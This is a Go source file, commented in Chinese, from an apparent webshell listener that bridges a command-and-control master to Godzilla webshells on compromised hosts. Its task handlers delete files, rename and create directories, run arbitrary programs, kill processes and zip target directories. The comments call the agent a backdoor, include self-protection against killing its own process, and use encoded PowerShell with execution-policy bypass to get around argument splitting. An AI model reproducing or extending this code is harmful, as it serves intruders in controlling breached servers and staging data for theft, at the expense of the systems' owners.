package bridge

// 0xA2 / 0xA7 / 0xA9 / 0xAA / 0xB0 / 0xB1 / 0xB2 的实现：
// 把 master 的任务内容翻译成「引擎原生方法」或「目标机命令」。
//
// 结果文案刻意与内置后门（core/fileopt.go / core/process.go / core/exec_file.go）
// 逐字对齐：master 前端、审计、操作员习惯都不用改。
//
// 一条重要约定：**业务失败不返回 error**。内置后门把失败原因写进任务结果、主机
// 仍算在线；这里如果返回 error，runTask 会把主机标离线（那是「通道断了」的语义）。
// 所以只有「连不上 / 会话失效」才返回 error，其余一律回可读文本。

import (
	"context"
	"encoding/base64"
	"fmt"
	"strconv"
	"strings"

	"xuantong/webshelllistener/engines"
)

// 新增支持的任务类型（与 master 任务目录一致）。
const (
	TaskProcList = "0xA2" // 进程快照（空内容）
	TaskDelete   = "0xA7" // 删除文件/空目录
	TaskZip      = "0xA9" // 压缩：目标路径,压缩包名
	TaskKill     = "0xAA" // 终止进程：PID
	TaskRename   = "0xB0" // 重命名：旧路径,新路径
	TaskMkdir    = "0xB1" // 建目录：完整路径
	TaskExecute  = "0xB2" // 直接执行程序：路径|参数
	TaskExit     = "0x001"
	TaskSetSleep = "0x002"
)

// 平台判定：用探测缓存（OsInfo/PHP_OS/OS），缺信息时按马的地址推断。
func hostPlatform(h *engines.Host) string { return osTypeOf(h.Info, h) }

func isWindows(h *engines.Host) bool { return hostPlatform(h) == "windows" }

// remoteBase / remoteDir 同时认 / 与 \ 两种分隔符（Windows 主机上报的路径
// 可能是 C:\inetpub\wwwroot，也可能是 C:/inetpub/wwwroot）。
func remoteBase(p string) string {
	p = strings.TrimRight(p, `/\`)
	if i := strings.LastIndexAny(p, `/\`); i >= 0 {
		return p[i+1:]
	}
	return p
}

func remoteDir(p string) string {
	p = strings.TrimRight(p, `/\`)
	if i := strings.LastIndexAny(p, `/\`); i >= 0 {
		if i == 0 {
			return p[:1]
		}
		return p[:i]
	}
	return "."
}

func remoteJoin(dir, name string) string {
	if dir == "" {
		return name
	}
	if strings.HasSuffix(dir, "/") || strings.HasSuffix(dir, `\`) {
		return dir + name
	}
	if strings.Contains(dir, `\`) && !strings.Contains(dir, "/") {
		return dir + `\` + name
	}
	return dir + "/" + name
}

// shQuote 是 POSIX 单引号转义（唯一安全的形式）。
func shQuote(s string) string { return "'" + strings.ReplaceAll(s, "'", `'\''`) + "'" }

// winPath 把路径归一成 cmd 能认的反斜杠：master 的建目录内容会是
// `C:/inetpub/wwwroot\name` 这种混合形态，cmd 见到 `/` 会当成开关。
func winPath(p string) string { return strings.ReplaceAll(p, "/", `\`) }

// winPathIf 只在 Windows 目标上归一分隔符。
func winPathIf(win bool, p string) string {
	if win {
		return winPath(p)
	}
	return p
}

// winCmd 用 System32 下的 cmd.exe 显式执行：哥斯拉的 C# 马不走 shell，直接把
// 首个 token 当可执行文件，mkdir/rd/move 这类内建命令必须挂在 cmd 下才存在。
func winCmd(script string) string {
	return `C:\Windows\System32\cmd.exe /c ` + script
}

// winPowerShell 用 -EncodedCommand（UTF-16LE Base64）执行脚本。
//
// 两个坑（Win7 + IIS 实测）：
//  1. 不在 cmd 里加 `< nul` 时 PowerShell 会一直等 stdin，父进程等不到 EOF →
//     任务一路超时；加了之后立刻返回。
//  2. 命令行带空格/引号时，马的参数拆分会把 PowerShell 参数拆坏（它会打印自带
//     用法帮助），编码成 Base64 后整段没有空格，彻底绕开拆分与转义。
func winPowerShell(script string) string {
	return `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe ` +
		`-NoProfile -NonInteractive -ExecutionPolicy Bypass -EncodedCommand ` + psEncoded(script) + ` < nul`
}

// winZipScript 生成「用资源管理器 COM 打 zip」的 PowerShell 脚本。
//
// CopyHere 是异步的：发起后轮询 zip 体积，直到不再是 22 字节的空头（或超时）。
// 目录/文件两种形态分开处理，空目录保持 22 字节空包（与内置后门语义一致）。
func winZipScript(src, dst string) string {
	q := func(s string) string { return strings.ReplaceAll(s, "'", "''") }
	return "if (Test-Path -LiteralPath '" + q(dst) + "') { Remove-Item -LiteralPath '" + q(dst) + "' -Force }; " +
		"$hdr=[byte[]](80,75,5,6,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0); " +
		"[IO.File]::WriteAllBytes('" + q(dst) + "',$hdr); " +
		"$sh=New-Object -ComObject Shell.Application; $zip=$sh.NameSpace('" + q(dst) + "'); " +
		"$it=Get-Item -LiteralPath '" + q(src) + "'; " +
		"if ($it.PSIsContainer) { $zip.CopyHere($sh.NameSpace('" + q(src) + "').Items(),16) } " +
		"else { $zip.CopyHere($sh.NameSpace($it.DirectoryName).ParseName($it.Name),16) }; " +
		"$n=0; while ($n -lt 50) { Start-Sleep -Milliseconds 200; if ((Get-Item -LiteralPath '" + q(dst) + "').Length -gt 22) { break }; $n++ }"
}

// psEncoded 把脚本编码成 PowerShell -EncodedCommand 需要的 UTF-16LE Base64。
// 用它就不用和 cmd.exe / Runtime.exec 的引号规则纠缠。
func psEncoded(script string) string {
	buf := make([]byte, 0, len(script)*2)
	for _, r := range script {
		if r > 0xFFFF {
			// 辅助平面字符：转成代理对（路径里几乎不会出现，稳妥处理）
			r -= 0x10000
			hi := 0xD800 + (r >> 10)
			lo := 0xDC00 + (r & 0x3FF)
			buf = append(buf, byte(hi), byte(hi>>8), byte(lo), byte(lo>>8))
			continue
		}
		buf = append(buf, byte(r), byte(r>>8))
	}
	return base64.StdEncoding.EncodeToString(buf)
}

// 命令成败标记。哥斯拉的 PHP 马在命令**没有输出**时会走到 trim(null)，
// PHP 8.x 直接抛弃用错误（ErrLine: 197 ErrorMsg: trim(): Passing null…），
// 一次成功的 `zip -rq` / `kill` 就被报成失败。所以：所有「不靠退出码」的命令
// 都套一层 `&& echo OK || echo FAIL`，既拿到成败，又保证输出非空。
const (
	okMark   = "__XL_OK__"
	failMark = "__XL_FAIL__"
)

// runCmd 执行命令，返回 (输出, 是否成功, 传输层错误)。
//
// 传输层错误（连不上、会话失效）才算 error；命令本身失败用 ok=false 表达。
func (n *Node) runCmd(ctx context.Context, ses engines.Session, h *engines.Host, script string) (string, bool, error) {
	if strings.Contains(script, `"`) {
		// 操作员参数里带双引号（0xB2 的 parm）时无法安全地再包一层，
		// 直接交给马的执行器：PHP/ASP/C# 本身就走 shell，Java 这种情况本就受限。
		out, err := ses.Exec(ctx, script)
		if err != nil {
			return "", false, err
		}
		return strings.TrimSpace(out), true, nil
	}
	tail := ` 2>&1 && echo ` + okMark + ` || echo ` + failMark
	var (
		out string
		err error
	)
	if isWindows(h) {
		// Windows 一律经 cmd.exe：`&&`/`||`/`2>&1` 与 mkdir/rd/move 这类内建命令
		// 都只有 cmd 认（哥斯拉的 C# 马是直接 Process.Start 首个 token 的）。
		out, err = ses.Exec(ctx, winCmd(script+tail))
	} else {
		out, err = ses.Exec(ctx, `sh -c "`+script+tail+`"`)
	}
	if err != nil {
		return "", false, err
	}
	ok := strings.Contains(out, okMark)
	// 去掉标记行，只把命令自身的输出留给调用方
	var lines []string
	for _, line := range strings.Split(out, "\n") {
		l := strings.TrimSpace(line)
		if l == okMark || l == failMark {
			continue
		}
		lines = append(lines, strings.TrimRight(line, "\r"))
	}
	return strings.TrimSpace(strings.Join(lines, "\n")), ok, nil
}

// ---------------------------------------------------------------- 0xA7 删除

func (n *Node) taskDelete(ctx context.Context, ses engines.Session, h *engines.Host, content string) (string, error) {
	target := strings.TrimSpace(content)
	if target == "" {
		return "删除失败！\n目标路径为空", nil
	}
	if target == "/" || target == `\` {
		return "文件：" + target + " 不允许删除！", nil
	}
	// 先判存在：删不存在的东西要明确说「不存在」，不能靠 rmdir 兜底把失败报成成功。
	if exists, err := n.remoteExists(ctx, ses, target); err != nil || !exists {
		return "删除失败！\n目标文件或目录不存在：" + target, nil
	}
	if err := ses.Delete(ctx, target); err != nil {
		// 哥斯拉的马端 deleteFile 是单文件删除（PHP 的 unlink / .NET 的 File.Delete
		// 都删不掉目录），而 master 的「删除」也用于空目录（内置后门 os.Remove
		// 两者都行）。这里补一次 rmdir/rd：只删空目录，不做递归删除。
		var cmd string
		if isWindows(h) {
			cmd = "rd " + winPath(target)
		} else {
			cmd = "rmdir " + shQuote(target)
		}
		if _, ok, _ := n.runCmd(ctx, ses, h, cmd); !ok {
			return "删除失败！\n" + err.Error(), nil
		}
		return "文件：" + target + " 删除成功！", nil
	}
	return "文件：" + target + " 删除成功！", nil
}

// ---------------------------------------------------------------- 0xB1 建目录

func (n *Node) taskMkdir(ctx context.Context, ses engines.Session, h *engines.Host, content string) (string, error) {
	path := strings.TrimSpace(content)
	if path == "" {
		return "创建目录失败：路径为空", nil
	}
	// 已存在要回「已经存在」，不能让 mkdir 的原始错误冒充成功（与内置后门同口径）。
	if exists, err := n.remoteExists(ctx, ses, path); err == nil && exists {
		return "文件或目录已经存在！", nil
	}
	if ops, ok := ses.(engines.FileOps); ok {
		if err := ops.Mkdir(ctx, winPathIf(isWindows(h), path)); err != nil {
			return err.Error(), nil
		}
		return "创建目录成功！", nil
	}
	var cmd string
	if isWindows(h) {
		cmd = "mkdir " + winPath(path)
	} else {
		cmd = "mkdir -p " + shQuote(path)
	}
	if _, ok, err := n.runCmd(ctx, ses, h, cmd); err != nil {
		return "", err
	} else if !ok {
		return "创建目录失败！", nil
	}
	return "创建目录成功！", nil
}

// remoteExists 判断远端路径是否已存在（列父目录比对名字，避免依赖单条命令的
// 退出码——webshell 的 exec 拿不到退出码）。
func (n *Node) remoteExists(ctx context.Context, ses engines.Session, path string) (bool, error) {
	parent := remoteDir(path)
	name := remoteBase(path)
	entries, err := ses.ListDir(ctx, parent)
	if err != nil {
		return false, err
	}
	for _, e := range entries {
		if e.Name == name {
			return true, nil
		}
	}
	// 兜底：Windows 根目录 / 相对路径列不出来时，再试列 path 本身。
	if _, err := ses.ListDir(ctx, path); err == nil {
		return true, nil
	}
	return false, nil
}

// ---------------------------------------------------------------- 0xB0 重命名

func (n *Node) taskRename(ctx context.Context, ses engines.Session, h *engines.Host, content string) (string, error) {
	oldPath, newPath, ok := strings.Cut(content, ",")
	oldPath, newPath = strings.TrimSpace(oldPath), strings.TrimSpace(newPath)
	if !ok || oldPath == "" || newPath == "" {
		return "参数信息有误！", nil
	}
	// 同名冲突先判，避免各语言 moveFile 的错误文案五花八门。
	if exists, err := n.remoteExists(ctx, ses, newPath); err == nil && exists {
		return "目标目录存在同名文件,或文件夹，无法用此名称重命名！", nil
	}
	if ops, ok := ses.(engines.FileOps); ok {
		if err := ops.Rename(ctx, winPathIf(isWindows(h), oldPath), winPathIf(isWindows(h), newPath)); err != nil {
			return err.Error(), nil
		}
		return "文件重命名成功！", nil
	}
	var cmd string
	if isWindows(h) {
		cmd = "move /Y " + winPath(oldPath) + " " + winPath(newPath)
	} else {
		cmd = "mv -f " + shQuote(oldPath) + " " + shQuote(newPath)
	}
	if _, ok, err := n.runCmd(ctx, ses, h, cmd); err != nil {
		return "", err
	} else if !ok {
		return "重命名失败！目标路径不可写或已被占用", nil
	}
	return "文件重命名成功！", nil
}

// ---------------------------------------------------------------- 0xB2 执行程序

func (n *Node) taskExecute(ctx context.Context, ses engines.Session, h *engines.Host, content string) (string, error) {
	path, params, ok := strings.Cut(content, "|")
	path = strings.TrimSpace(path)
	if !ok || path == "" {
		return "执行程序任务参数错误：缺少参数分隔符", nil
	}
	var cmd string
	if isWindows(h) {
		cmd = winPath(path)
	} else {
		cmd = shQuote(path)
	}
	if strings.TrimSpace(params) != "" {
		cmd += " " + strings.TrimSpace(params)
	}
	out, ok, err := n.runCmd(ctx, ses, h, cmd)
	if err != nil {
		return "程序：" + path + " 执行失败！报错：" + err.Error(), nil
	}
	if !ok {
		return "程序：" + path + " 执行失败！报错：" + firstNonEmpty(out, "命令返回非零退出码"), nil
	}
	return "执行成功!\n" + out, nil
}

// ---------------------------------------------------------------- 0xAA 终止进程

func (n *Node) taskKill(ctx context.Context, ses engines.Session, h *engines.Host, content string) (string, error) {
	pidStr := strings.TrimSpace(content)
	pid, err := strconv.Atoi(pidStr)
	if err != nil || pid <= 0 {
		return "终止进程任务参数错误", nil
	}
	// 与 master 侧同口径的自我保护：后门自身 PID 与关键系统 PID 一律拒绝。
	if self := strings.TrimSpace(h.Info["CurrentProcess"]); self != "" && self == pidStr {
		return "拒绝终止后门自身进程", nil
	}
	if isWindows(h) {
		if pid == 0 || pid == 4 {
			return "拒绝终止系统进程", nil
		}
	} else if pid == 1 {
		return "拒绝终止系统进程", nil
	}

	var cmd string
	if isWindows(h) {
		cmd = "C:\\Windows\\System32\\taskkill.exe /F /PID " + pidStr
	} else {
		cmd = "kill -9 " + pidStr
	}
	if out, ok, err := n.runCmd(ctx, ses, h, cmd); err != nil {
		return "", err
	} else if !ok {
		return "终止进程失败：" + firstNonEmpty(out, "目标进程不存在或权限不足"), nil
	}
	if name := processNameOf(h.Info, int32(pid)); name != "" {
		return fmt.Sprintf("已终止进程 PID %d（%s）", pid, name), nil
	}
	return fmt.Sprintf("已终止进程 PID %d", pid), nil
}

// ---------------------------------------------------------------- 0xA9 压缩

func (n *Node) taskZip(ctx context.Context, ses engines.Session, h *engines.Host, content string) (string, error) {
	target, saveName, ok := strings.Cut(content, ",")
	target, saveName = strings.TrimSpace(target), remoteBase(strings.TrimSpace(saveName))
	if !ok || target == "" || saveName == "" {
		return "参数信息有误！", nil
	}
	base := remoteBase(target)
	// 压缩包落在目标的**同级**：目录也按同级算，避免包把自己装进去。
	//
	// 内置后门这里对目录又多做了一次 Dir（落到祖父目录），看起来是笔误——
	// 压缩 /var/www/html 会把 html.zip 写到 /var 之外。本节点按「同级」实现，
	// master 只展示我们回的结果文案，不解析路径，所以没有兼容性影响。
	dir := remoteDir(target)
	zipPath := remoteJoin(dir, saveName)

	if exists, err := n.remoteExists(ctx, ses, zipPath); err == nil && exists {
		return "文件：" + zipPath + " 已经存在！", nil
	}

	if isWindows(h) {
		// Win7 自带 .NET 4.0，没有 System.IO.Compression.FileSystem（4.5 才有），
		// Add-Type 会报「找不到程序集」。改用 Shell.Application 的 CopyHere：
		// 先写 22 字节空 ZIP 头，再让资源管理器把目标塞进去——Win7 起都能用。
		script := winZipScript(winPath(target), winPath(zipPath))
		out, ok, err := n.runCmd(ctx, ses, h, winPowerShell(script))
		if err != nil {
			return "", err
		}
		if !ok {
			return "创建压缩文件错误！" + firstNonEmpty(out, "PowerShell 执行失败"), nil
		}
		return "压缩文件成功，保存到：" + zipPath, nil
	}

	script := "cd " + shQuote(dir) + " && zip -rq " + shQuote(saveName) + " " + shQuote(base)
	out, ok, err := n.runCmd(ctx, ses, h, script)
	if err != nil {
		return "", err
	}
	if !ok {
		// 空目录时 zip 会拒绝创建（Nothing to do）。这种「合法但无内容」的场景
		// 按内置后门的语义成功返回，产出一个 22 字节的空 ZIP（PK\005\006 + 18×0）——
		// 不依赖 python/zip，只用 printf 的八进制转义。
		if strings.Contains(out, "Nothing to do") {
			empty := "printf '\\120\\113\\005\\006\\000\\000\\000\\000\\000\\000\\000\\000\\000\\000\\000\\000\\000\\000\\000\\000\\000\\000' > " + shQuote(zipPath)
			if _, eok, eerr := n.runCmd(ctx, ses, h, empty); eerr == nil && eok {
				return "压缩文件成功，保存到：" + zipPath, nil
			}
		}
		return "创建压缩文件错误！" + firstNonEmpty(out, "zip 返回非零退出码"), nil
	}
	return "压缩文件成功，保存到：" + zipPath, nil
}

// ---------------------------------------------------------------- 0x001 / 0x002

// taskExit：webshell 没有常驻进程可退出。照实说明，并把台账置离线——
// 否则 master 点「下线」后仍显示在线，操作员会以为指令没生效。
func (n *Node) taskExit(ctx context.Context, ses engines.Session, h *engines.Host, content string) (string, error) {
	n.store.DropSession(h.ID)
	n.store.Touch(h.ID, false, nil)
	return "已下达退出指令。webshell 无常驻进程，节点侧已把该主机标记为离线；重新上线请重新投放马并刷新探测。", nil
}

// taskSetSleep：webshell 的心跳由 master 轮询驱动，睡眠间隔不生效。
// 记录请求值以便审计，但不改写 HostInfoMsg.sleep_time（凭据 TTL 由它推导）。
func (n *Node) taskSetSleep(ctx context.Context, ses engines.Session, h *engines.Host, content string) (string, error) {
	sec := strings.TrimSpace(content)
	if sec == "" {
		sec = "1"
	}
	if v, err := strconv.Atoi(sec); err != nil || v < 1 {
		sec = "1"
	}
	n.store.SetInfo(h.ID, map[string]string{"_sleep_req": sec})
	return "已记录睡眠间隔 " + sec + " 秒。webshell 无常驻心跳，实际刷新节奏由 master 轮询与节点探测决定。", nil
}
